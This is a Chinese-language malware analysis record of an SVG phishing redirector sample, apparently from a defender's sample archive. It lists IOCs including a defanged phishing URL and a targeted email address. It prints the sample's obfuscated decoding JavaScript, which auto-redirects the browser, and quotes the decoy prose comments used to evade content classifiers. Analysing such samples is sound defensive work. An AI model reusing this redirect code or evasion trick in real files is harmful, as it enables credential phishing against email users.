# [sample] 英文散文注释对抗与 data: URI Base64 脚本 SVG 钓鱼跳板样本（bwd.svg · d3e9144f）

* **攻击类型**：Web SVG 走私与重定向钓鱼跳板 · 合成英文散文 XML 注释对抗内容分类器、`<foreignObject>` 嵌套 `data:application/ecmascript;base64` 脚本及多步算术逆序解码重定向
* **活跃时间与地区**：2025-03-24 首次捕获 · 面向企业邮箱目标（解码重定向 URI 末尾包含 `bwiedemann@bihl-wiedemann[.]de`）；受害规模与涉案金额未在原始样本档案中披露
* **涉事软件与样本**：
  * **诱饵样本文件名与体积**：`bwd.svg`（SVG 矢量文档，体积 `4,063` 字节）
  * **恶意家族**：`AIPoeticComment-DataURI-SVGPhish`
  * **解码后重定向目标**：`hxxps://renfu[.]de/voip/QD4QL737uQKxvkWUYsYhamFKvACsII6R8PfJ7rJUFkWfvLtY5dxIlKkdnzOm26fFrJbpZ7E92JG5ifusTBt1vF1mUxvExDk3ZHXk12tXEKV8ecKKidrEcWIwlTEbJatOUnZ7cV5Uo6Fa6nJygTkgBdOSoClBc1d5nOGece8aOICyrSPDnISoOSGzifa7lS47438mpCvz/z2LnS9WrCIIe9tnmx0rqqEKtfMseBOoEeOUE9DMrWKPihsSZjd8isb1Rp22Bh7B0QRxKWV5GQAdsOUkCtgthvQlSv3BomOzJkH2l51JyPM0ab7XAjnSiLzIJ8DDOsT1R6y5awIVlwn5J2RdkZEUAbTN0DTQzB1WlVX1Kw8VtgJlEEQOfNAiXF5KOxaJnUhqv0uKGtYLS/bwiedemann@bihl-wiedemann[.]de`
  * **SHA-256**：`d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/AIPoeticComment-DataURI-SVGPhish_d3e9144f5d9d_d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/AIPoeticComment-DataURI-SVGPhish_d3e9144f5d9d8b9a.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：散文注释稀释 SVG 附件投递

* **行为序列与强迫交互**：
  1. 攻击者投递名为 `bwd.svg` 的 SVG 矢量图附件，并在文件头部、标签间隙及 `<![CDATA[...]]>` 脚本块内多处插入完整句式的英文散文 XML 注释，用以干扰基于文本语义和 n-gram 的邮件内容过滤模型。
* **真实诱骗原话 / 界面文案**：原文未披露邮件投递正文话术。

#### 阶段 2：`<foreignObject>` 加载 `data:` Base64 内联脚本并解码跳转

* **行为序列与强迫交互**：
  1. 受害者在浏览器中打开 `bwd.svg` 后，SVG 通过 `<foreignObject width="100%" height="100%">` 嵌入 XHTML `<body>`。
  2. 首段内联 `<script type="application/ecmascript">` 初始化空变量 `merimo = '';`，随后通过 `<script src="data:application/ecmascript;base64,...">` 执行 Base64 封装的重定向脚本。
  3. 解码脚本调用 `duruwo(xipusa)` 对混淆串执行字符反转、字符集剔除与十六进制算术映射，实时还原出指向 `renfu[.]de/voip/.../bwiedemann@bihl-wiedemann[.]de` 的跳转地址，并立即执行 `window.location.href = pecolo + merimo`。
  4. 脚本同时包含回退 DOM 分支，尝试获取 `id="sahice"` 元素赋值 `href` 并设 `style.display = "block"`（该 `4,063` 字节本地样本中未定义 `#sahice` 节点）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（`4,063` 字节 SVG 本地实样无可见正文或按钮文本，打开即经内联脚本自动跳转）。

#### 阶段 3：远端 VoIP 主题落地页与静态边界

* **行为序列与强迫交互**：
  1. 浏览器经自动重定向跳转至外部域名 `renfu[.]de` 下的 `/voip/` 路径并携带长令牌及预填邮箱 `bwiedemann@bihl-wiedemann[.]de`，进入后续凭据窃取页面。
  2. 静态边界说明：当前本地 `.svg` 样本自身不含任何登录表单或 `<input type="password">` 控件，仅作为反检测跳转跳板；最终落地页视觉与交互界面取决于外部主机 `renfu[.]de`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远端 `renfu[.]de` 落地页内容未包含在当前单文件样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **生成式英文散文 XML 注释（5 处分布于 SVG 与 CDATA 间隙）**：
```xml
<!--  The explorer composed a beautiful painting in the desert.  -->
<!--  The child painted a curious thought while sailing across the seas.  -->
```
* **`data:` URI Base64 内联脚本与多步字符还原结构**：
  * 脚本主体以 `data:application/ecmascript;base64,...` 挂载，解码后先逆序、再去除 `[xqzmv]` 噪声字符、再按 `-` 切分执行 `(parseInt(hex, 16) - 7) / 3` 还原目标 URL：
```javascript
function duruwo(str) {
    let cibeme = str.split("").reverse().join("");
    let kariye = cibeme.replace(/[xqzmv]/g, "");
    return kariye.split("-").map(hex => String.fromCharCode((parseInt(hex, 16) - 7) / 3)).join("");
}
const xipusa = "631-331-19-...-f31"; // 还原为 hxxps://renfu[.]de/voip/.../bwiedemann@bihl-wiedemann[.]de
const pecolo = duruwo(xipusa);
if (pecolo) { window.location.href = pecolo + merimo; }
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 SVG 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`AIPoeticComment-DataURI-SVGPhish`；原始文件名 `bwd.svg`）
  * **SHA-256**：`d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/AIPoeticComment-DataURI-SVGPhish_d3e9144f5d9d_d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/AIPoeticComment-DataURI-SVGPhish_d3e9144f5d9d8b9a.svg`
  * **本地历史归档样本路径**：[d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/d3e9144f5d9d8b9a/d3e9144f5d9d8b9a6046ba64600c3cbe7fe30efe6b627d4bd4ec4311a30c0002.svg)
